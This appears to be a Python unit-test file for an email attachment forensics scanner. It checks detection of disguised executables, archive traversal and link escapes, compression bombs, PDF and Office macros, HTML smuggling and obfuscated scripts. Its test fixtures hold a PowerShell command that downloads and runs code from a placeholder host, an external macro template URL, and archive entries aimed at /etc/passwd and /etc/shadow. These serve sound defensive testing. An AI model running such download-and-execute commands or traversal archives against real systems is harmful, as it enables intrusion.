"""Phase 8.4 attachment forensics tests. Written, NOT executed by the author; verification is independent."""
import builtins
import bz2
import gzip
import hashlib
import io
import lzma
import socket
import tarfile
import time
import unittest
from types import SimpleNamespace
import zipfile
from email.message import EmailMessage
from unittest import mock

import attachment_forensics as AF
import report

PE = b"MZ" + b"\x90" * 58 + (64).to_bytes(4, "little") + b"PE\x00\x00" + bytes(range(256)) * 4
PDF_PLAIN = b"%PDF-1.4\n1 0 obj << /Type /Catalog >> endobj\ntrailer << /Root 1 0 R >>\n%%EOF"


def make_zip(members, comp=zipfile.ZIP_DEFLATED):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", comp) as z:
        for name, data in members:
            z.writestr(name, data)
    return buf.getvalue()


def make_encrypted_zip(name="secret.txt", payload=b"data"):
    """Stored ZIP whose local header AND central-directory entry carry general-purpose flag bit 0 (encrypted); written by patching the
    bytes because ZipFile.writestr clears the bit. Payload is not actually encrypted (the engine only reads the flag)."""
    b = bytearray(make_zip([(name, payload)], comp=zipfile.ZIP_STORED))
    assert bytes(b[:4]) == b"PK\x03\x04"
    b[6] |= 0x01                                           # local file header flags (offset 6)
    cd = bytes(b).find(b"PK\x01\x02")
    assert cd > 0
    b[cd + 8] |= 0x01                                      # central directory flags (offset 8)
    return bytes(b)


def make_tar(members):
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w") as tf:
        for name, data in members:
            ti = tarfile.TarInfo(name)
            ti.size = len(data)
            tf.addfile(ti, io.BytesIO(data))
    return buf.getvalue()


def make_tar_ex(entries):
    """entries: (name, kind, data|linkname, mode) with kind file|sym|hard|fifo|dir."""
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w") as tf:
        for name, kind, payload, mode in entries:
            ti = tarfile.TarInfo(name)
            ti.mode = mode
            if kind == "file":
                ti.size = len(payload)
                tf.addfile(ti, io.BytesIO(payload))
                continue
            ti.type = {"sym": tarfile.SYMTYPE, "hard": tarfile.LNKTYPE, "fifo": tarfile.FIFOTYPE, "dir": tarfile.DIRTYPE}[kind]
            if kind in ("sym", "hard"):
                ti.linkname = payload
            tf.addfile(ti)
    return buf.getvalue()


def make_sparse_tar(extra_files=()):
    """GNU-format TAR holding one sparse-type member (header only) plus ordinary members."""
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w", format=tarfile.GNU_FORMAT) as tf:
        for name, data in extra_files:
            ti = tarfile.TarInfo(name)
            ti.size = len(data)
            tf.addfile(ti, io.BytesIO(data))
        sp = tarfile.TarInfo("sparse.bin")
        sp.type = tarfile.GNUTYPE_SPARSE
        sp.size = 0
        tf.addfile(sp)
    return buf.getvalue()


def parsed(*atts):
    return {"attachments": [{"filename": n, "size": len(d), "risky": False, "data": d} for n, d in atts]}


def run(*atts, raw=None):
    return AF.analyze(raw=raw, parsed=parsed(*atts))


def subtypes(res):
    return {f["subtype"] for f in res["findings"]}


def find(res, sub):
    return [f for f in res["findings"] if f["subtype"] == sub]


class IdentificationTests(unittest.TestCase):
    def test_signatures(self):
        for data, t in ((PE, "pe"), (PDF_PLAIN, "pdf"), (make_zip([("a.txt", b"x")]), "zip"), (b"{\\rtf1 hi}", "rtf"), (b"\x89PNG\r\n\x1a\n" + b"\0" * 20, "png"), (b"Rar!\x1a\x07\x00" + b"\0" * 8, "rar")):
            self.assertEqual(AF.identify(data, "f")["type"], t)

    def test_text_and_script(self):
        self.assertEqual(AF.identify(b"hello world\n" * 10, "a.txt")["type"], "text")
        self.assertEqual(AF.identify(b"WScript.Echo 1\n", "a.vbs")["type"], "script")
        self.assertEqual(AF.identify(bytes(range(256)) * 4, "x.bin")["type"], "unknown")

    def test_sha256_and_metadata_preserved(self):
        res = run(("Invoice.pdf", PDF_PLAIN))
        a = res["attachments"][0]
        self.assertEqual(a["sha256"], hashlib.sha256(PDF_PLAIN).hexdigest())
        self.assertEqual((a["filename"], a["size"], a["detected_type"]), ("Invoice.pdf", len(PDF_PLAIN), "pdf"))

    def test_declared_mime_from_raw(self):
        m = EmailMessage()
        m["From"], m["To"], m["Subject"] = "a@example.test", "b@example.test", "s"
        m.set_content("x")
        m.add_attachment(PE, maintype="application", subtype="pdf", filename="report.pdf")
        res = AF.analyze(raw=m.as_bytes(), parsed=parsed(("report.pdf", PE)))
        self.assertEqual(res["attachments"][0]["declared_mime"], "application/pdf")
        self.assertIn("mime_signature_mismatch", subtypes(res))
        self.assertEqual(find(res, "mime_signature_mismatch")[0]["severity"], "high")


class MasqueradeTests(unittest.TestCase):
    def test_exe_named_pdf(self):
        res = run(("invoice.pdf", PE))
        f = find(res, "extension_signature_mismatch")[0]
        self.assertEqual(f["severity"], "high")
        self.assertEqual(f["classification"], "confirmed_observation")
        self.assertIn("executable_content", subtypes(res))

    def test_double_extension_and_bidi(self):
        self.assertIn("suspicious_filename", subtypes(run(("invoice.pdf.exe", PE))))
        self.assertIn("suspicious_filename", subtypes(run(("invoice\u202egpj.exe", PE))))

    def test_matching_name_and_type_no_mismatch(self):
        res = run(("a.pdf", PDF_PLAIN), ("b.exe", PE))
        self.assertNotIn("extension_signature_mismatch", subtypes(res))

    def test_benign_text_clean(self):
        res = run(("notes.txt", b"just plain notes\n" * 20))
        self.assertEqual(res["findings"], [])
        self.assertEqual(res["status"], "ok")

    def test_no_attachments(self):
        self.assertEqual(AF.analyze(parsed={"attachments": []})["status"], "not_applicable")
        self.assertEqual(AF.analyze()["status"], "not_applicable")


class ArchiveTests(unittest.TestCase):
    def test_traversal_and_absolute(self):
        res = run(("a.zip", make_zip([("../../evil.txt", b"x"), ("/etc/passwd", b"y"), ("C:\\win.ini", b"z")])))
        self.assertEqual(find(res, "path_traversal")[0]["severity"], "high")
        self.assertIn("absolute_path", subtypes(res))

    def test_executable_member_and_disguised_member(self):
        res = run(("a.zip", make_zip([("setup.exe", PE), ("photo.jpg", PE)])))
        self.assertIn("executable_or_script_members", subtypes(res))
        self.assertIn("member_type_or_size_mismatch", subtypes(res))

    def test_nested_archive_and_depth_limit(self):
        inner = make_zip([("x.exe", PE)])
        res = run(("a.zip", make_zip([("inner.zip", inner)])))
        self.assertIn("nested_archives", subtypes(res))
        self.assertTrue(any(f["member_path"] and "inner.zip" in f["member_path"] for f in res["findings"]))
        deep = b"data"
        for _ in range(AF.MAX_DEPTH + 2):
            deep = make_zip([("n.zip", deep)])
        res = run(("deep.zip", deep))
        self.assertEqual(res["status"], "partial")
        self.assertTrue(any(x.startswith("archive_depth_limit") for x in res["limits_hit"]))

    def test_encrypted_flag(self):
        blob = make_encrypted_zip()
        import struct
        self.assertEqual(struct.unpack("<H", blob[6:8])[0] & 1, 1)                      # local header carries the flag
        cd = blob.find(b"PK\x01\x02")
        self.assertEqual(struct.unpack("<H", blob[cd + 8:cd + 10])[0] & 1, 1)           # central directory carries the flag
        self.assertTrue(zipfile.ZipFile(io.BytesIO(blob)).infolist()[0].flag_bits & 1)
        res = run(("e.zip", blob))
        self.assertIn("encrypted_entries", subtypes(res))
        self.assertEqual(res["status"], "partial")
        self.assertTrue(res["incomplete"])

    def test_compression_ratio(self):
        res = run(("bomb.zip", make_zip([("zeros.bin", b"\0" * (3 * 1024 * 1024))])))
        self.assertIn("suspicious_compression_ratio", subtypes(res))

    def test_zip_hidden_in_comment_is_not_ok(self):
        inner = make_zip([("payload.exe", PE)])
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as z:
            z.writestr("readme.txt", b"ordinary")
            z.comment = inner
        res = run(("a.zip", buf.getvalue()))
        self.assertNotEqual(res["status"], "ok")
        self.assertTrue(res["incomplete"])
        self.assertTrue(subtypes(res) & {"hidden_zip_content", "zip_preflight_rejected", "malformed_archive"})
        self.assertTrue(any(x.startswith("zip_preflight_rejected") for x in res["limits_hit"]))
        self.assertEqual(res["attachments"][0]["status"], "unsupported")

    def test_zip_hidden_behind_prefix_in_non_zip_file(self):
        res = run(("doc.pdf", PDF_PLAIN + b"\0" * 64 + make_zip([("x.exe", PE)])))
        self.assertEqual(res["status"], "partial")
        self.assertTrue(subtypes(res) & {"hidden_zip_after_file", "hidden_zip_content", "zip_preflight_rejected", "malformed_archive"})

    def test_pdf_followed_by_valid_zip(self):
        zdata = make_zip([("payload.exe", PE), ("note.txt", b"hi")])
        for name in ("invoice.pdf", "invoice.bin"):               # signature-based, not extension-based
            res = run((name, PDF_PLAIN + zdata))
            a = res["attachments"][0]
            self.assertEqual(a["detected_type"], "pdf")
            self.assertEqual(res["status"], "partial")
            self.assertTrue(res["incomplete"])
            self.assertEqual(a["status"], "unsupported")
            f = find(res, "hidden_zip_after_file")[0]
            self.assertEqual(f["severity"], "high")
            self.assertEqual(f["classification"], "suspicious_indicator")
            self.assertEqual(f["observed"]["container_type"], "pdf")
            self.assertEqual(f["observed"]["prefix_length"], len(PDF_PLAIN))
            self.assertTrue(f["observed"]["local_header_at_offset"])
            self.assertTrue(f["observed"]["pdf_eof_marker_before_zip"])
            self.assertTrue(any(x.startswith("hidden_zip_after_file") for x in res["limits_hit"]))
            self.assertTrue(any("NOT inspected" in x for x in f["limitations"]))

    def test_appended_zip_skips_af_detailed_zip_analysis(self):
        """Verifies only the attachment-forensics parser path: AF's own zipfile reference is proxied, while antivirus_scan keeps the real
        zipfile module so its existing preflight (which may build a ZipFile internally) runs normally."""
        data = PDF_PLAIN + make_zip([("a.txt", b"hello")])        # built before AF.zipfile is proxied
        parser_zipfile = SimpleNamespace(ZipFile=mock.Mock(side_effect=AssertionError("AF parser must not build ZipFile")))
        with mock.patch.object(AF, "zipfile", parser_zipfile):
            res = run(("a.pdf", data))
        parser_zipfile.ZipFile.assert_not_called()
        self.assertEqual(res["status"], "partial")
        self.assertIn("hidden_zip_after_file", subtypes(res))
        self.assertNotIn("zip_preflight_rejected", subtypes(res))
        self.assertFalse(find(res, "nested_archives"))            # no detailed member analysis happened

    def test_helper_facts_and_negatives(self):
        data = PDF_PLAIN + make_zip([("a.txt", b"hello")])
        facts = AF._hidden_zip_after_file(data, AF.identify(data, "a.pdf"))
        self.assertEqual(facts["prefix_length"], len(PDF_PLAIN))
        self.assertIsNone(AF._hidden_zip_after_file(PDF_PLAIN, AF.identify(PDF_PLAIN, "a.pdf")))                       # plain PDF
        z = make_zip([("a.txt", b"hello")])
        self.assertIsNone(AF._hidden_zip_after_file(z, AF.identify(z, "a.zip")))                                       # ordinary ZIP
        self.assertEqual(run(("a.pdf", PDF_PLAIN))["status"], "ok")

    def test_legitimate_self_extracting_zip_compatibility(self):
        data = PE + make_zip([("setup.txt", b"hello")])
        ident = AF.identify(data, "setup.exe")
        self.assertEqual(ident["type"], "pe")
        self.assertIsNone(AF._hidden_zip_after_file(data, ident))                      # executable stub + ZIP is never judged by the appended-ZIP rule
        res = run(("setup.exe", data))
        self.assertNotIn("hidden_zip_after_file", subtypes(res))
        self.assertIn("executable_content", subtypes(res))                              # still reported as an executable
        if AF._zip_preflight(data) is None:                                             # validator accepts this SFX layout: behaviour unchanged
            self.assertNotIn("zip_preflight_rejected", " ".join(res["limits_hit"]))
        else:                                                                           # validator rejects it: reported, never complete
            self.assertEqual(res["status"], "partial")

    def test_appended_zip_with_validator_unavailable_fails_closed(self):
        data = PDF_PLAIN + make_zip([("a.txt", b"hello")])
        with mock.patch.object(AF, "_av", None):
            res = run(("a.pdf", data))
        self.assertEqual(res["status"], "partial")

    def test_clean_zip_still_passes_preflight(self):
        res = run(("a.zip", make_zip([("a.txt", b"hello")])))
        self.assertEqual(res["status"], "ok")
        self.assertEqual(res["findings"], [])

    def test_preflight_unavailable_fails_closed(self):
        with mock.patch.object(AF, "_av", None):
            res = run(("a.zip", make_zip([("a.txt", b"hello")])))
            plain = run(("a.txt", b"plain text\n" * 5))
        self.assertEqual(res["status"], "partial")
        self.assertEqual(plain["status"], "ok")

    def test_preflight_runs_before_zipfile(self):
        data = make_zip([("a.txt", b"hello")])                   # built before ZipFile is patched
        with mock.patch.object(AF, "_zip_preflight", return_value="malformed ZIP structure (test)"), mock.patch.object(AF.zipfile, "ZipFile", side_effect=AssertionError("parsed")):
            res = run(("a.zip", data))
        self.assertEqual(res["status"], "partial")

    def test_tar_identified_and_now_inspected(self):
        """Phase 8.5: TAR is still identified by structure (not extension) but its contents are now inspected in memory."""
        for name in ("data.tar", "data.bin"):
            res = run((name, make_tar([("notes.txt", b"ordinary text file\n" * 5)])))
            a = res["attachments"][0]
            self.assertEqual(a["detected_type"], "tar")
            self.assertIn("ustar", a["signature_basis"])
            self.assertEqual(a["archive"]["entries"], 1)
            self.assertEqual(res["status"], "ok")
            self.assertFalse(find(res, "unsupported_archive_format"))

    def test_plain_text_is_not_tar(self):
        self.assertEqual(AF.identify(b"ustar is a word\n" * 100, "a.txt")["type"], "text")

    def test_malformed_zip_is_explicit(self):
        res = run(("bad.zip", b"PK\x03\x04" + b"garbage" * 20))
        self.assertIn("malformed_archive", subtypes(res))
        self.assertEqual(res["status"], "partial")

    def test_entry_count_limit(self):
        with mock.patch.object(AF, "MAX_ENTRIES", 5):
            res = run(("many.zip", make_zip([("f%d.txt" % i, b"x") for i in range(20)])))
        self.assertIn("excessive_entries", subtypes(res))
        self.assertEqual(res["status"], "partial")

    def test_decompression_budget(self):
        inner = make_zip([("a.txt", b"x" * 1000)])
        with mock.patch.object(AF, "MAX_TOTAL_DECOMPRESS", 10):
            res = run(("a.zip", make_zip([("inner.zip", inner)])))
        self.assertIn("decompression_budget_limit", res["limits_hit"])
        self.assertEqual(res["status"], "partial")

    def test_unsupported_formats_are_gaps_not_clean(self):
        for data in (b"Rar!\x1a\x07\x00" + b"\0" * 20, b"7z\xbc\xaf\x27\x1c" + b"\0" * 20):
            res = run(("a.bin", data))
            self.assertEqual(res["status"], "partial")
            self.assertEqual(find(res, "unsupported_archive_format")[0]["classification"], "unsupported_inspection")


class Phase85ArchiveContentTests(unittest.TestCase):
    def test_traversal_absolute_and_executable_members(self):
        res = run(("a.tar", make_tar([("../../evil.txt", b"x"), ("/etc/cron.d/x", b"y"), ("run.exe", PE), ("photo.jpg", PE)])))
        self.assertEqual(find(res, "path_traversal")[0]["severity"], "high")
        self.assertIn("absolute_path", subtypes(res))
        self.assertIn("executable_or_script_members", subtypes(res))
        self.assertIn("member_type_or_size_mismatch", subtypes(res))
        self.assertTrue(any(f["member_path"] == "run.exe" for f in res["findings"] if f["subtype"] == "executable_content"))

    def test_links_special_and_permissions(self):
        res = run(("l.tar", make_tar_ex([("lnk", "sym", "../../etc/passwd", 0o777), ("h", "hard", "/etc/shadow", 0o644), ("pipe", "fifo", None, 0o644),
                                         ("suid", "file", b"x" * 10, 0o4755), ("ok", "sym", "sibling.txt", 0o777)])))
        self.assertIn("link_entries", subtypes(res))
        esc = find(res, "link_target_escape")[0]
        self.assertEqual(esc["severity"], "high")
        self.assertEqual(esc["observed"]["count"], 2)
        self.assertIn("special_file_member", subtypes(res))
        self.assertIn("setuid_setgid_member", subtypes(res))

    def test_symlink_path_write_and_duplicates(self):
        res = run(("d.tar", make_tar_ex([("link", "sym", "/tmp", 0o777), ("link/payload.txt", "file", b"x", 0o644), ("dup.txt", "file", b"one", 0o644), ("DUP.txt", "file", b"twotwo", 0o644)])))
        self.assertEqual(find(res, "symlink_path_write")[0]["severity"], "high")
        d = find(res, "duplicate_member_paths")[0]
        self.assertEqual(d["severity"], "high")
        self.assertEqual(d["observed"]["conflicting"], 1)

    def test_links_are_never_followed_or_extracted(self):
        data = make_tar_ex([("lnk", "sym", "/etc/passwd", 0o777), ("a.txt", "file", b"hello world\n" * 5, 0o644)])
        with mock.patch.object(tarfile.TarFile, "extract", side_effect=AssertionError("extract")), mock.patch.object(tarfile.TarFile, "extractfile", side_effect=AssertionError("extractfile")), \
                mock.patch.object(tarfile.TarFile, "extractall", side_effect=AssertionError("extractall")):
            res = AF.analyze(parsed=parsed(("a.tar", data)))
        self.assertIn("link_entries", subtypes(res))

    def test_nested_zip_member_inspected_with_member_path(self):
        res = run(("n.tar", make_tar([("inner.zip", make_zip([("../x.txt", b"x")]))])))
        self.assertTrue(any(f["subtype"] == "path_traversal" and f["member_path"] == "inner.zip" for f in res["findings"]))
        self.assertEqual(res["attachments"][0]["archive"]["nested_archives"], 1)

    def test_nested_tar_depth_limit(self):
        deep = make_tar([("leaf.txt", b"x" * 40)])
        for i in range(AF.MAX_DEPTH + 1):
            deep = make_tar([("n%d.tar" % i, deep)])
        res = run(("deep.tar", deep))
        self.assertEqual(res["status"], "partial")
        self.assertTrue(any(x.startswith("archive_depth_limit") for x in res["limits_hit"]))

    def test_html_member_uses_smuggling_engine(self):
        html = b"<script>var d=atob('aGk=');var b=new Blob([d]);var u=URL.createObjectURL(b);var a=document.createElement('a');a.download='x';a.click();</script>"
        res = run(("h.tar", make_tar([("page.html", html)])))
        f = find(res, "html_smuggling_in_member")[0]
        self.assertEqual(f["classification"], "suspicious_indicator")
        self.assertEqual(f["member_path"], "page.html")

    def test_pdf_and_script_members(self):
        pdf = b"%PDF-1.4\n1 0 obj << /OpenAction << /S /JavaScript /JS (x) >> >> endobj"
        res = run(("p.tar", make_tar([("a.pdf", pdf), ("r.ps1", b"powershell -enc AAAA; IEX (New-Object Net.WebClient).DownloadString('http://x.example.test/a')")])))
        self.assertIn("pdf_active_content", subtypes(res))
        self.assertIn("script_content", subtypes(res))

    def test_member_count_limit(self):
        with mock.patch.object(AF, "MAX_ARCHIVE_MEMBERS", 3):
            res = run(("m.tar", make_tar([("f%d.txt" % i, b"hello world\n" * 5) for i in range(10)])))
        self.assertEqual(res["status"], "partial")
        self.assertIn("excessive_entries", subtypes(res))
        self.assertTrue(any(x.startswith("archive_member_limit") for x in res["limits_hit"]))

    def test_member_byte_read_and_total_limits(self):
        data = make_tar([("big.bin", b"A" * 1000), ("b.txt", b"hello world\n" * 5)])
        with mock.patch.object(AF, "MAX_MEMBER_BYTES", 100):
            res = run(("m.tar", data))
        self.assertEqual(res["status"], "partial")
        self.assertTrue(any(x.startswith("member_over_read_limit") for x in res["limits_hit"]))
        with mock.patch.object(AF, "MAX_MEMBER_READS", 1):
            res = run(("m.tar", data))
        self.assertTrue(any(x.startswith("member_read_limit") for x in res["limits_hit"]))
        with mock.patch.object(AF, "MAX_ARCHIVE_DECOMPRESSED", 500):
            res = run(("m.tar", data))
        self.assertTrue(any(x.startswith("archive_decompressed_bytes_limit") for x in res["limits_hit"]))
        self.assertEqual(res["status"], "partial")

    def test_long_name_and_time_limit(self):
        res = run(("n.tar", make_tar([("a" * 300 + ".txt", b"hello world\n" * 5)])))
        self.assertIn("very_long_name", subtypes(res))
        with mock.patch.object(AF, "MAX_SECONDS", -1):
            res = run(("t.tar", make_tar([("a.txt", b"hello world\n" * 5)])))
        self.assertEqual(res["status"], "partial")
        self.assertTrue(any(x.startswith("attachment_time_limit") for x in res["limits_hit"]))

    def test_truncated_tar_is_not_clean(self):
        full = make_tar([("a.bin", bytes(range(256)) * 4)])
        res = run(("t.tar", full[:700]))
        self.assertNotEqual(res["status"], "ok")
        self.assertTrue(subtypes(res) & {"declared_size_inconsistent", "malformed_archive"})

    def test_clean_tar_is_ok(self):
        res = run(("c.tar", make_tar([("a.txt", b"hello world\n" * 5), ("b.txt", b"more text here\n" * 5)])))
        self.assertEqual((res["status"], res["findings"]), ("ok", []))

    def test_zero_length_file_is_not_sparse_and_stays_ok(self):
        res = run(("z.tar", make_tar([("empty.txt", b""), ("a.txt", b"hello world\n" * 5)])))
        self.assertEqual((res["status"], res["findings"]), ("ok", []))
        self.assertEqual(res["attachments"][0]["archive"]["status"], "inspected")

    def test_sparse_member_is_explicit_gap_and_partial(self):
        data = make_sparse_tar([("a.txt", b"hello world\n" * 5), ("empty.txt", b"")])
        with tarfile.open(fileobj=io.BytesIO(data), mode="r:") as tf:              # fixture sanity: the member really is sparse
            self.assertEqual([m.issparse() for m in tf.getmembers()], [False, False, True])
        res = run(("s.tar", data))
        self.assertEqual(res["attachments"][0]["detected_type"], "tar")
        self.assertEqual(res["attachments"][0]["archive"]["status"], "partial")
        self.assertEqual(res["status"], "partial")
        self.assertTrue(res["incomplete"])
        self.assertTrue(any(x.startswith("sparse_member_not_inspected") for x in res["limits_hit"]))
        f = find(res, "sparse_member_not_inspected")[0]
        self.assertEqual(f["classification"], "unsupported_inspection")
        self.assertEqual(f["member_path"], "sparse.bin")
        self.assertIn("not inspected", f["explanation"])
        self.assertIsNone(f["confidence_score"])

    def test_sparse_member_reaches_evidence_as_uncertain(self):
        import investigation_agent as ia
        res = run(("s.tar", make_sparse_tar()))
        reg, fnd = ia.build_scan_evidence({"scan_id": ia.scan_id_for(b"x"), "attachment_forensics": res})
        self.assertTrue([f for f in fnd if f["kind"] == "uncertain"])

    def test_gzip_plain_text_ok(self):
        res = run(("a.txt.gz", gzip.compress(b"plain text content\n" * 20)))
        a = res["attachments"][0]
        self.assertEqual((a["detected_type"], res["status"]), ("gzip", "ok"))
        self.assertEqual(res["findings"], [])

    def test_gzip_inner_executable_and_tgz_members(self):
        res = run(("p.gz", gzip.compress(PE)))
        self.assertTrue(any(f["subtype"] == "executable_content" and f["member_path"] == "p" for f in res["findings"]))
        tgz = gzip.compress(make_tar([("../x.txt", b"x"), ("s.vbs", b"WScript.Echo 1")]))
        res = run(("a.tgz", tgz))
        self.assertIn("path_traversal", subtypes(res))
        self.assertEqual(res["attachments"][0]["archive"]["inner_type"], "tar")

    def test_gzip_bomb_ratio_and_limit(self):
        bomb = gzip.compress(b"\0" * (3 * 1024 * 1024))
        self.assertIn("suspicious_compression_ratio", subtypes(run(("b.gz", bomb))))
        with mock.patch.object(AF, "MAX_ARCHIVE_DECOMPRESSED", 1024 * 1024):
            res = run(("b.gz", bomb))
        self.assertEqual(res["status"], "partial")
        self.assertIn("decompression_limit_reached", subtypes(res))
        self.assertTrue(any(x.startswith("archive_decompressed_bytes_limit") for x in res["limits_hit"]))

    def test_gzip_trailing_truncated_corrupt_and_isize(self):
        good = gzip.compress(b"plain text content\n" * 20)
        res = run(("t.gz", good + b"junk-appended"))
        self.assertIn("gzip_trailing_data", subtypes(res))
        self.assertEqual(res["status"], "partial")
        self.assertEqual(run(("t.gz", good[:len(good) // 2]))["status"], "partial")
        self.assertIn("truncated_gzip", subtypes(run(("t.gz", good[:len(good) // 2]))))
        self.assertEqual(run(("c.gz", good[:10] + b"\xff" * 30))["status"], "partial")
        bad = good[:-4] + (12345).to_bytes(4, "little")
        res = run(("i.gz", bad))
        self.assertIn("declared_size_inconsistent", subtypes(res))
        self.assertNotIn("malformed_archive", subtypes(res))
        f = find(res, "declared_size_inconsistent")[0]
        self.assertEqual(f["observed"], {"declared_isize": 12345, "observed": len(b"plain text content\n" * 20)})
        self.assertEqual(f["classification"], "confirmed_observation")

    def test_gzip_bad_trailer_still_inspects_content(self):
        """A stream whose ISIZE/CRC lie is still inflated and its content inspected (zlib's strict mode would have discarded the output)."""
        good = gzip.compress(PE)
        for label, bad in (("isize", good[:-4] + (1).to_bytes(4, "little")), ("crc", good[:-8] + b"\x00\x00\x00\x00" + good[-4:])):
            res = run(("p.gz", bad))
            self.assertNotIn("malformed_archive", subtypes(res), label)
            self.assertTrue(any(f["subtype"] == "executable_content" and f["member_path"] == "p" for f in res["findings"]), label)
        self.assertIn("gzip_checksum_mismatch", subtypes(run(("p.gz", good[:-8] + b"\x00\x00\x00\x00" + good[-4:]))))
        self.assertNotIn("gzip_checksum_mismatch", subtypes(run(("p.gz", good[:-4] + (1).to_bytes(4, "little")))))

    def test_gzip_valid_stream_has_no_trailer_findings(self):
        res = run(("a.txt.gz", gzip.compress(b"plain text content\n" * 20)))
        self.assertEqual((res["status"], res["findings"]), ("ok", []))

    def test_gzip_bad_trailer_plus_trailing_data_keeps_both_findings(self):
        good = gzip.compress(b"plain text content\n" * 20)
        res = run(("t.gz", good[:-4] + (7).to_bytes(4, "little") + b"junk"))
        self.assertTrue({"declared_size_inconsistent", "gzip_trailing_data"} <= subtypes(res))
        self.assertEqual(res["status"], "partial")

    def test_gzip_genuinely_malformed_streams_keep_their_findings(self):
        good = gzip.compress(b"plain text content\n" * 20)
        corrupt = good[:10] + b"\xff" * (len(good) - 10)                    # invalid deflate data: no trailer to blame
        res = run(("c.gz", corrupt))
        self.assertIn("malformed_archive", subtypes(res))
        self.assertEqual((res["status"], res["attachments"][0]["archive"]["status"]), ("partial", "unsupported"))
        for cut in (len(good) // 2, len(good) - 3):                         # truncated body, truncated trailer
            res = run(("t.gz", good[:cut]))
            self.assertIn("truncated_gzip", subtypes(res), cut)
            self.assertNotIn("declared_size_inconsistent", subtypes(res), cut)
            self.assertEqual(res["status"], "partial", cut)
        res = run(("h.gz", b"\x1f\x8b\x08\x08" + b"\x00" * 6 + b"no-terminator" * 3))     # FNAME never terminated
        self.assertEqual(res["status"], "partial")
        self.assertTrue(res["limits_hit"])

    def test_gzip_lenient_path_is_bounded(self):
        bomb = gzip.compress(b"\0" * (3 * 1024 * 1024))
        bad = bomb[:-4] + (5).to_bytes(4, "little")
        with mock.patch.object(AF, "MAX_ARCHIVE_DECOMPRESSED", 1024 * 1024):
            res = run(("b.gz", bad))
        self.assertEqual(res["status"], "partial")
        self.assertIn("decompression_limit_reached", subtypes(res))

    def test_gzip_depth_and_budget(self):
        data = b"x" * 100
        for _ in range(AF.MAX_DEPTH + 2):
            data = gzip.compress(data)
        res = run(("g.gz", data))
        self.assertEqual(res["status"], "partial")
        with mock.patch.object(AF, "MAX_TOTAL_DECOMPRESS", 50):
            res = run(("g.gz", gzip.compress(b"plain text content\n" * 20)))
        self.assertEqual(res["status"], "partial")

    def test_gzip_original_name_traversal(self):
        import zlib
        body = b"echo hi\n"
        co = zlib.compressobj(9, zlib.DEFLATED, -15)
        deflated = co.compress(body) + co.flush()
        # hand-built header: GzipFile would strip directories, so FNAME is written explicitly (flag bit 3)
        blob = b"\x1f\x8b\x08\x08" + (0).to_bytes(4, "little") + b"\x00\xff" + b"../../evil.sh\x00" + deflated + zlib.crc32(body).to_bytes(4, "little") + len(body).to_bytes(4, "little")
        self.assertEqual(AF._gzip_name(blob), "../../evil.sh")
        res = run(("x.gz", blob))
        self.assertIn("gzip_original_name_suspicious", subtypes(res))

    def test_rar_7z_cab_iso_remain_unsupported(self):
        for data in (b"Rar!\x1a\x07\x00" + b"\0" * 20, b"7z\xbc\xaf\x27\x1c" + b"\0" * 20, b"MSCF" + b"\0" * 30):
            res = run(("a.bin", data))
            self.assertEqual(res["status"], "partial")
            self.assertEqual(find(res, "unsupported_archive_format")[0]["classification"], "unsupported_inspection")

    def test_evidence_and_report_for_archive_findings(self):
        import investigation_agent as ia
        res = run(("a.tar", make_tar([("../x.exe", PE)])))
        reg, fnd = ia.build_scan_evidence({"scan_id": ia.scan_id_for(b"x"), "attachment_forensics": res})
        self.assertTrue([e for e in reg if e["type"] == "AF"])
        md = "\n".join(report.attachment_forensics_md({"attachment_forensics": res}))
        self.assertIn("path_traversal", md)
        self.assertEqual(ia.validate_scan_register({"scan_id": ia.scan_id_for(b"x"), "evidence_register": reg, "scan_findings": fnd}), [])


class DocumentTests(unittest.TestCase):
    def test_pdf_active_content(self):
        pdf = b"%PDF-1.4\n1 0 obj << /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >> endobj"
        f = find(run(("a.pdf", pdf)), "pdf_active_content")[0]
        self.assertEqual(f["severity"], "high")
        self.assertEqual(f["classification"], "suspicious_indicator")

    def test_pdf_name_obfuscation(self):
        pdf = b"%PDF-1.4\n1 0 obj << /J#61vaScript (x) >> endobj"
        f = find(run(("a.pdf", pdf)), "pdf_active_content")[0]
        self.assertTrue(any("obfuscation" in i["label"] for i in f["indicators"]))

    def test_pdf_embedded_launch_and_encrypt(self):
        res = run(("a.pdf", b"%PDF-1.4\n<< /Launch /EmbeddedFile /Encrypt >>"))
        self.assertIn("pdf_encrypted", subtypes(res))
        self.assertEqual(res["status"], "partial")

    def test_plain_pdf_clean(self):
        self.assertEqual(run(("a.pdf", PDF_PLAIN))["findings"], [])

    def test_docm_macro_and_external_template(self):
        rels = b'<Relationships><Relationship Id="r1" Type="http://x/relationships/attachedTemplate" Target="http://evil.example.test/t.dotm" TargetMode="External"/></Relationships>'
        z = make_zip([("[Content_Types].xml", b'<Types>macroEnabled</Types>'), ("word/document.xml", b"<w/>"), ("word/vbaProject.bin", b"\xd0\xcf\x11\xe0"), ("word/_rels/document.xml.rels", rels)])
        res = run(("a.docm", z))
        self.assertEqual(res["attachments"][0]["detected_type"], "docx")
        self.assertEqual(find(res, "ooxml_macro")[0]["severity"], "high")
        f = find(res, "ooxml_external_relationships")[0]
        self.assertEqual(f["observed"]["relationships"][0]["host"], "evil.example.test")
        self.assertNotIn("/t.dotm", repr(f["observed"]))              # host only, no path

    def test_docx_without_macro_is_clean(self):
        z = make_zip([("[Content_Types].xml", b"<Types/>"), ("word/document.xml", b"<w/>")])
        self.assertEqual(run(("a.docx", z))["findings"], [])

    def test_docx_extension_on_plain_zip_is_mismatch(self):
        self.assertIn("extension_signature_mismatch", subtypes(run(("a.docx", make_zip([("x.txt", b"x")])))))

    def test_legacy_office_and_rtf(self):
        ole = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\0" * 64 + b"_VBA_PROJECT AutoOpen"
        self.assertIn("legacy_office_macro_indicator", subtypes(run(("a.doc", ole))))
        self.assertIn("rtf_embedded_object", subtypes(run(("a.rtf", b"{\\rtf1 {\\object\\objemb{\\*\\objdata 00}}}"))))


class ScriptTests(unittest.TestCase):
    def test_obfuscated_powershell(self):
        ps = b"powershell -enc AAAA; IEX (New-Object Net.WebClient).DownloadString('http://x.example.test/a')"
        f = find(run(("run.ps1", ps)), "script_content")[0]
        self.assertIn(f["severity"], ("medium", "high"))
